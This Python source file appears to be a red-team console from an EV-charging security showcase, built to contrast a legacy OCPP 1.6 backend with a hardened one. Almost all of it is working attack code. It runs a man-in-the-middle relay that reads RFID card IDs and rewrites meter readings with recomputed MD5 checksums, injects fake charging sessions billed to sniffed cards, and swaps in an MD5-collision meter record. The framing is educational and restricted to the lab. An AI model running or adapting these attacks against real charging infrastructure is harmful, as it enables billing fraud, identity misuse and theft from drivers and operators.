"""Red-team console for the showcase (run on the attacker laptop, against your own lab only).

    python -m showcase.attacker_console --legacy ws://vedant-book6.local:9100 --secure wss://vedant-book6.local:9000

Opens http://127.0.0.1:8666. It does three things, each against the LEGACY CSMS and the
SECURECHARGE CSMS so the audience sees the difference:

1. Man in the middle: an intercepting relay on :9200. Point the charger's legacy operator address
   at it (standing in for a rogue access point or a compromised router). It shows the plaintext
   traffic and can rewrite the bill in transit, recomputing the MD5 checksum.
2. Ghost session: inject a fake 40 kWh session billed to a sniffed RFID card.
3. MD5 collision: replace the sealed meter record with its published-collision twin (same MD5,
   INR 1.20 instead of INR 150.00). No new collision is computed: the Wang-Yu pair is reused.

Against SecureCharge the attacker first needs the charger's TLS certificate (refused without it).
With a stolen certificate (showcase/stolen/) the attacker still lacks the HMAC key, so every
forgery is refused by SC2.
"""

from __future__ import annotations

import argparse
import asyncio
import dataclasses
import inspect
import json
import secrets
import socket as pysocket
import ssl
import threading
import time
from collections import deque
from http.server import ThreadingHTTPServer
from pathlib import Path
from typing import Any
from urllib.parse import urlsplit

from websockets.asyncio.client import connect as async_connect
from websockets.asyncio.server import serve
from websockets.exceptions import ConnectionClosed, InvalidHandshake, InvalidURI

from securecharge import security
from securecharge.crypto import md5_hex, sha3_256_hex
from securecharge.keys import Keyring
from securecharge.legacy import add_legacy_integrity
from securecharge.messages import format_inr, price_for
from securecharge.targeted import (
    HONEST_START_WH,
    HONEST_STOP_WH,
    SUBSTITUTED_STOP_WH,
    build_pair,
    make_call,
    read_record,
)
from securecharge.transport import Envelope

from .common import (
    ATTACK_UI_PORT,
    CP,
    DRIVER_TAG,
    RELAY_PORT,
    JsonHandler,
    describe,
    start_call,
    stop_call,
    uid,
    ws_connect,
)

STOLEN = Path(__file__).with_name("stolen")
GHOST_WH = 40_000
_PROXY_KW = {"proxy": None} if "proxy" in inspect.signature(async_connect).parameters else {}


def _local_ip(towards: str) -> str:
    try:
        probe = pysocket.socket(pysocket.AF_INET, pysocket.SOCK_DGRAM)
        probe.connect((urlsplit(towards).hostname or "8.8.8.8", 9))
        address = probe.getsockname()[0]
        probe.close()
        return address
    except OSError:
        return "this-laptop-ip"


class Attacker:
    def __init__(self, legacy: str, secure: str, kid: str) -> None:
        self.lock = threading.Lock()
        self.legacy, self.secure, self.kid = legacy.rstrip("/"), secure.rstrip("/"), kid
        self.tamper = False
        self.tamper_wh = SUBSTITUTED_STOP_WH - HONEST_START_WH  # bill the victim 0.1 kWh
        self.use_stolen = False
        self.connections = 0
        self.intercepted: deque[dict[str, Any]] = deque(maxlen=60)
        self.results: deque[dict[str, Any]] = deque(maxlen=20)
        self.pending_starts: dict[str, int] = {}
        self.starts: dict[int, int] = {}
        self.seen_tags: list[str] = []
        self.connector = 1
        self.record_a, self.record_b = build_pair(HONEST_STOP_WH, SUBSTITUTED_STOP_WH)

    # ---------------------------------------------------------------- state for the UI
    def state(self) -> dict[str, Any]:
        stolen = (STOLEN / "gateway.pem").exists() and (STOLEN / "gateway-key.pem").exists()
        with self.lock:
            return {
                "legacy": self.legacy,
                "secure": self.secure,
                "kid": self.kid,
                "tamper": self.tamper,
                "tamper_wh": self.tamper_wh,
                "use_stolen": self.use_stolen and stolen,
                "stolen_available": stolen,
                "relay": {
                    "port": RELAY_PORT,
                    "address": f"ws://{_local_ip(self.legacy)}:{RELAY_PORT}",
                    "name": f"ws://{pysocket.gethostname().lower()}.local:{RELAY_PORT}",
                    "connections": self.connections,
                },
                "seen_tags": self.seen_tags[-3:],
                "intercepted": list(self.intercepted),
                "results": list(self.results),
                "collision": {
                    "md5_a": md5_hex(self.record_a),
                    "md5_b": md5_hex(self.record_b),
                    "sha3_a": sha3_256_hex(self.record_a)[:24],
                    "sha3_b": sha3_256_hex(self.record_b)[:24],
                    "bill_a": format_inr(price_for(HONEST_STOP_WH - HONEST_START_WH), "INR "),
                    "bill_b": format_inr(price_for(SUBSTITUTED_STOP_WH - HONEST_START_WH), "INR "),
                    "differing_bytes": sum(x != y for x, y in zip(self.record_a, self.record_b)),
                },
            }

    def configure(self, body: dict[str, Any]) -> dict[str, Any]:
        with self.lock:
            for field in ("legacy", "secure"):
                if field in body:
                    url = str(body[field]).strip().rstrip("/")
                    if urlsplit(url).scheme not in ("ws", "wss") or not urlsplit(url).hostname:
                        return {"ok": False, "error": f"{field} must be a ws:// or wss:// URL"}
                    setattr(self, field, url)
            if "tamper" in body:
                self.tamper = bool(body["tamper"])
            if "use_stolen" in body:
                self.use_stolen = bool(body["use_stolen"])
            if "kid" in body and str(body["kid"]).strip():
                self.kid = str(body["kid"]).strip()
        return {"ok": True}

    def clear(self) -> dict[str, Any]:
        with self.lock:
            self.intercepted.clear()
            self.results.clear()
        return {"ok": True}

    def _note(self, direction: str, text: str, *, tampered: str = "", exposed: str = "") -> None:
        with self.lock:
            self.intercepted.appendleft(
                {
                    "time": time.strftime("%H:%M:%S"),
                    "dir": direction,
                    "text": text,
                    "tampered": tampered,
                    "exposed": exposed,
                }
            )

    # ---------------------------------------------------------------- 1. man in the middle
    def on_request(self, wire: str) -> str:
        try:
            frame = json.loads(wire)
            envelope = Envelope.from_frame(frame)
        except ValueError:
            self._note("charger -> operator", "unparseable frame (encrypted or unknown)")
            return wire
        payload = envelope.payload
        tag = payload.get("idTag")
        exposed = ""
        if tag:
            exposed = f"RFID card {tag} readable"
            with self.lock:
                if tag not in self.seen_tags:
                    self.seen_tags.append(tag)
        if envelope.action == "StartTransaction":
            with self.lock:
                self.pending_starts[envelope.unique_id] = payload["meterStart"]
        if envelope.action == "StopTransaction" and self.tamper:
            with self.lock:
                meter_start = self.starts.get(payload.get("transactionId"))
            if meter_start is not None:
                forged = dict(payload, meterStop=meter_start + self.tamper_wh)
                rewritten = add_legacy_integrity(envelope.with_payload(forged))
                before, after = payload["meterStop"] - meter_start, self.tamper_wh
                self._note(
                    "charger -> operator",
                    describe(rewritten.to_frame()),
                    tampered=(
                        f"meterStop {payload['meterStop']} -> {forged['meterStop']} Wh "
                        f"({before / 1000:.2f} -> {after / 1000:.2f} kWh, {format_inr(price_for(before), 'INR ')} -> "
                        f"{format_inr(price_for(after), 'INR ')}); MD5 {envelope.legacy['value'][:8]}.. -> "
                        f"{rewritten.legacy['value'][:8]}.. recomputed"
                    ),
                    exposed=exposed,
                )
                return rewritten.to_bytes().decode()
        self._note("charger -> operator", describe(frame), exposed=exposed)
        return wire

    def on_reply(self, wire: str) -> None:
        try:
            frame = json.loads(wire)
        except ValueError:
            return
        if isinstance(frame, list) and len(frame) == 3 and frame[0] == 3 and isinstance(frame[2], dict):
            with self.lock:
                meter_start = self.pending_starts.pop(frame[1], None)
                if meter_start is not None and isinstance(frame[2].get("transactionId"), int):
                    self.starts[frame[2]["transactionId"]] = meter_start
        self._note("operator -> charger", describe(frame))

    async def relay(self, victim) -> None:
        path = victim.request.path
        with self.lock:
            self.connections += 1
            upstream_url = self.legacy + path
        peer = victim.remote_address[0] if victim.remote_address else "?"
        self._note("network", f"victim charger {peer} connected to the relay; forwarding to {upstream_url}")
        try:
            async with async_connect(
                upstream_url, subprotocols=["ocpp1.6"], open_timeout=5, max_size=65536, **_PROXY_KW
            ) as operator:

                async def charger_to_operator():
                    async for wire in victim:
                        await operator.send(self.on_request(wire if isinstance(wire, str) else wire.decode()))

                async def operator_to_charger():
                    async for wire in operator:
                        text = wire if isinstance(wire, str) else wire.decode()
                        self.on_reply(text)
                        await victim.send(text)

                tasks = [asyncio.create_task(charger_to_operator()), asyncio.create_task(operator_to_charger())]
                await asyncio.wait(tasks, return_when=asyncio.FIRST_COMPLETED)
                for task in tasks:
                    task.cancel()
        except (OSError, InvalidHandshake, InvalidURI, ConnectionClosed) as exc:
            self._note("network", f"could not reach the operator at {upstream_url}: {type(exc).__name__}")
        finally:
            with self.lock:
                self.connections -= 1

    # ---------------------------------------------------------------- shared senders
    def _next_connector(self) -> int:
        with self.lock:
            self.connector = 2 + (self.connector - 1) % 7  # cycles 2..8; connector 1 belongs to the real charger
            return self.connector

    def _send_legacy(self, call) -> list[Any] | str:
        try:
            with ws_connect(f"{self.legacy}/{CP}", subprotocols=["ocpp1.6"]) as conn:
                conn.send(add_legacy_integrity(call).to_bytes().decode())
                return json.loads(conn.recv(timeout=10))
        except Exception as exc:  # noqa: BLE001 - every failure is a result to show
            return f"{type(exc).__name__}: {exc}"

    def _tls(self) -> ssl.SSLContext:
        context = ssl.create_default_context()
        context.check_hostname, context.verify_mode = False, ssl.CERT_NONE  # the attacker does not care who answers
        if self.use_stolen and (STOLEN / "gateway.pem").exists():
            context.load_cert_chain(STOLEN / "gateway.pem", STOLEN / "gateway-key.pem")
        return context

    def _send_secure(self, envelope: Envelope) -> list[Any] | dict | str:
        try:
            with ws_connect(f"{self.secure}/{CP}", ssl=self._tls(), subprotocols=["securecharge.sc2"]) as conn:
                conn.send(envelope.to_bytes().decode())
                return json.loads(conn.recv(timeout=10))
        except ConnectionClosed as exc:
            if exc.rcvd is None:
                return (
                    "TLS handshake refused: the CSMS demands a charger certificate (mutual TLS); nothing was delivered"
                )
            if exc.rcvd.code == 1008:
                return (
                    f"refused, connection closed ({exc.rcvd.code} {exc.rcvd.reason}): unsigned messages are forbidden"
                )
            return f"CSMS closed the connection ({exc.rcvd.code}: {exc.rcvd.reason})"
        except Exception as exc:  # noqa: BLE001
            text = str(exc) or type(exc).__name__
            if "certificate" in text.lower() or isinstance(exc, (ssl.SSLError, ConnectionResetError, InvalidHandshake)):
                return f"TLS handshake refused: the CSMS demands a charger certificate ({type(exc).__name__}: {text})"
            return f"{type(exc).__name__}: {text}"

    def _forge(self, call) -> Envelope:
        """An SC2 envelope signed with the attacker's own key under the charger's (public) key id."""
        fake = Keyring({self.kid: secrets.token_bytes(32)}, self.kid, {self.kid: CP})
        return security.attach(add_legacy_integrity(call), fake, ts=int(time.time()), charge_point_id=CP)

    @staticmethod
    def _accepted(reply: Any) -> bool:
        inner = reply.get("ocpp") if isinstance(reply, dict) else reply
        return isinstance(inner, list) and inner and inner[0] == 3

    def _secure_attempts(self, call) -> tuple[bool, list[str]]:
        lines = [f"TLS client certificate: {'STOLEN charger certificate' if self.use_stolen else 'none'}"]
        unsigned = self._send_secure(add_legacy_integrity(call))
        lines.append(f"unsigned MD5 message  -> {unsigned if isinstance(unsigned, str) else describe(unsigned)}")
        forged = self._send_secure(self._forge(call))
        lines.append(f"forged HMAC-SHA3 tag  -> {forged if isinstance(forged, str) else describe(forged)}")
        return self._accepted(unsigned) or self._accepted(forged), lines

    def _result(self, attack: str, target: str, success: bool, lines: list[str]) -> dict[str, Any]:
        result = {
            "time": time.strftime("%H:%M:%S"),
            "attack": attack,
            "target": target,
            "success": success,
            "lines": lines,
        }
        with self.lock:
            self.results.appendleft(result)
        return {"ok": True, "result": result}

    # ---------------------------------------------------------------- 2. ghost session
    def ghost(self, target: str) -> dict[str, Any]:
        tag = self.seen_tags[-1] if self.seen_tags else DRIVER_TAG
        meter = 70_000
        start = start_call(meter, connector=self._next_connector(), id_tag=tag)
        name = f"Ghost session: {GHOST_WH / 1000:.0f} kWh billed to card {tag}"
        if target == "secure":
            success, lines = self._secure_attempts(start)
            return self._result(name, "SecureCharge CSMS", success, lines)
        opened = self._send_legacy(start)
        lines = [
            f"StartTransaction as {CP} (no login needed) -> {opened if isinstance(opened, str) else describe(opened)}"
        ]
        if not self._accepted(opened):
            return self._result(name, "Legacy CSMS", False, lines)
        txid = opened[2]["transactionId"]
        closed = self._send_legacy(stop_call(txid, meter + GHOST_WH, id_tag=tag))
        lines.append(
            f"StopTransaction #{txid}, MD5 computed by attacker -> {closed if isinstance(closed, str) else describe(closed)}"
        )
        success = self._accepted(closed)
        if success:
            lines.append(f"victim billed {format_inr(price_for(GHOST_WH), 'INR ')} for a session that never happened")
        return self._result(name, "Legacy CSMS", success, lines)

    # ---------------------------------------------------------------- 3. MD5 collision
    def collision(self, target: str) -> dict[str, Any]:
        name = "MD5 collision: swap the sealed meter record"
        connector = self._next_connector()
        start = start_call(HONEST_START_WH, connector=connector)
        twin = self._with_tx(make_call(self.record_b), None)
        if target == "secure":
            success, lines = self._secure_attempts(twin)
            return self._result(name, "SecureCharge CSMS", success, lines)
        opened = self._send_legacy(start)
        lines = [
            f"session opened at {HONEST_START_WH / 1000:.3f} kWh -> {opened if isinstance(opened, str) else describe(opened)}"
        ]
        if not self._accepted(opened):
            return self._result(name, "Legacy CSMS", False, lines)
        txid = opened[2]["transactionId"]
        naive = bytearray(self.record_a)
        naive[136:140] = SUBSTITUTED_STOP_WH.to_bytes(4, "big")  # edit the honest bank directly
        reply = self._send_legacy(self._with_tx(make_call(bytes(naive)), txid))
        lines.append(
            f"1) edited record, MD5 {md5_hex(bytes(naive))[:12]}.. -> {reply if isinstance(reply, str) else describe(reply)}"
        )
        reply = self._send_legacy(self._with_tx(make_call(self.record_b), txid))
        lines.append(
            f"2) collision twin, MD5 {md5_hex(self.record_b)[:12]}.. (= sealed record) -> "
            f"{reply if isinstance(reply, str) else describe(reply)}"
        )
        success = self._accepted(reply)
        if success:
            honest = format_inr(price_for(HONEST_STOP_WH - HONEST_START_WH), "INR ")
            forged = format_inr(price_for(read_record(self.record_b) - HONEST_START_WH), "INR ")
            lines.append(f"12.50 kWh delivered, billed {forged} instead of {honest}; the MD5 seal still verifies")
        return self._result(name, "Legacy CSMS", success, lines)

    @staticmethod
    def _with_tx(call, txid: int | None):
        payload = dict(call.payload, transactionId=txid or 1)
        return dataclasses.replace(call.with_payload(payload), unique_id=uid("stop"))


def _run_relay(app: Attacker, host: str, port: int) -> None:
    async def main() -> None:
        async with serve(app.relay, host, port, subprotocols=["ocpp1.6"], max_size=65536, compression=None):
            await asyncio.Future()

    asyncio.run(main())


class AttackHandler(JsonHandler):
    PAGE = "attacker.html"
    GET_ROUTES = {"/api/state": lambda app: app.state()}
    POST_ROUTES = {
        "/api/config": lambda app, body: app.configure(body),
        "/api/clear": lambda app, body: app.clear(),
        "/api/ghost": lambda app, body: app.ghost(body.get("target", "legacy")),
        "/api/collision": lambda app, body: app.collision(body.get("target", "legacy")),
    }


def main() -> int:
    parser = argparse.ArgumentParser(description="SecureCharge showcase red-team console (lab use only)")
    parser.add_argument("--legacy", default="ws://vedant-book6.local:9100", help="legacy CSMS (vulnerable model)")
    parser.add_argument("--secure", default="wss://vedant-book6.local:9000", help="SecureCharge CSMS")
    parser.add_argument("--kid", default="cp-01-showcase", help="the charger's key id (not secret)")
    parser.add_argument("--relay-port", type=int, default=RELAY_PORT)
    parser.add_argument("--ui-port", type=int, default=ATTACK_UI_PORT)
    args = parser.parse_args()
    app = Attacker(args.legacy, args.secure, args.kid)
    threading.Thread(target=_run_relay, args=(app, "0.0.0.0", args.relay_port), daemon=True).start()
    server = ThreadingHTTPServer(("127.0.0.1", args.ui_port), AttackHandler)
    server.daemon_threads = True
    server.app = app
    print(f"Red-team console: http://127.0.0.1:{args.ui_port}   relay on 0.0.0.0:{args.relay_port} -> {args.legacy}")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
